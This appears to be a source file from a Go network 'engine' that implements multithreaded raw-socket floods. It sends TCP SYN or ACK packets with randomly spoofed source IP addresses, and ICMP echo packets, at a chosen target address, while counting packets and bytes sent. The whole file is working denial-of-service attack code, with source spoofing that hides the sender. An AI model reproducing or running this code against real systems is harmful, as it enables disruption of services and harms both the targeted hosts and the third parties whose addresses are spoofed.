package engine

import (
	"context"
	"fmt"
	"net"
	"syscall"
)

func rawSocketError(err error) error {
	return fmt.Errorf("raw socket unavailable: %v (syn/ack/icmp require root or CAP_NET_RAW)", err)
}

func (s *Session) startTCPRaw(ctx context.Context, cfg Config) error {
	dstIP := net.ParseIP(cfg.IP).To4()
	if dstIP == nil {
		return fmt.Errorf("raw methods require an IPv4 target")
	}
	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_RAW, syscall.IPPROTO_TCP)
	if err != nil {
		return rawSocketError(err)
	}
	if err := syscall.SetsockoptInt(fd, syscall.IPPROTO_IP, syscall.IP_HDRINCL, 1); err != nil {
		syscall.Close(fd)
		return rawSocketError(err)
	}

	flags := byte(tcpFlagSYN)
	if cfg.Method == "ack" {
		flags = tcpFlagACK
	}
	dst := &syscall.SockaddrInet4{Port: cfg.Port}
	copy(dst.Addr[:], dstIP)

	go func() {
		<-ctx.Done()
		syscall.Close(fd)
	}()

	for i := 0; i < cfg.Threads; i++ {
		s.wg.Add(1)
		go s.tcpRawWorker(ctx, fd, dst, dstIP, flags)
	}
	return nil
}

func (s *Session) tcpRawWorker(ctx context.Context, fd int, dst *syscall.SockaddrInet4, dstIP net.IP, flags byte) {
	defer s.wg.Done()
	r := newRand()
	for ctx.Err() == nil {
		src := randomSpoofIP(r)
		srcPort := uint16(r.Intn(65535) + 1)
		seq := r.Uint32()
		ack := r.Uint32()
		pkt := buildTCPPacket(src, dstIP, srcPort, uint16(dst.Port), seq, ack, flags, uint16(r.Uint32()))
		if !s.lim.acquire(ctx) {
			break
		}
		if err := syscall.Sendto(fd, pkt, 0, dst); err != nil {
			if ctx.Err() != nil {
				break
			}
			s.stats.errors.Add(1)
			continue
		}
		s.stats.sent.Add(1)
		s.stats.bytes.Add(uint64(len(pkt)))
	}
}

func (s *Session) startICMP(ctx context.Context, cfg Config) error {
	dstIP := net.ParseIP(cfg.IP).To4()
	if dstIP == nil {
		return fmt.Errorf("raw methods require an IPv4 target")
	}
	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_RAW, syscall.IPPROTO_ICMP)
	if err != nil {
		return rawSocketError(err)
	}
	dst := &syscall.SockaddrInet4{}
	copy(dst.Addr[:], dstIP)

	go func() {
		<-ctx.Done()
		syscall.Close(fd)
	}()

	for i := 0; i < cfg.Threads; i++ {
		s.wg.Add(1)
		go s.icmpWorker(ctx, fd, dst)
	}
	return nil
}

func (s *Session) icmpWorker(ctx context.Context, fd int, dst *syscall.SockaddrInet4) {
	defer s.wg.Done()
	r := newRand()
	payload := make([]byte, 8)
	for ctx.Err() == nil {
		r.Read(payload)
		msg := buildICMPEcho(uint16(r.Uint32()), uint16(r.Uint32()), payload)
		if !s.lim.acquire(ctx) {
			break
		}
		if err := syscall.Sendto(fd, msg, 0, dst); err != nil {
			if ctx.Err() != nil {
				break
			}
			s.stats.errors.Add(1)
			continue
		}
		s.stats.sent.Add(1)
		s.stats.bytes.Add(uint64(len(msg)))
	}
}
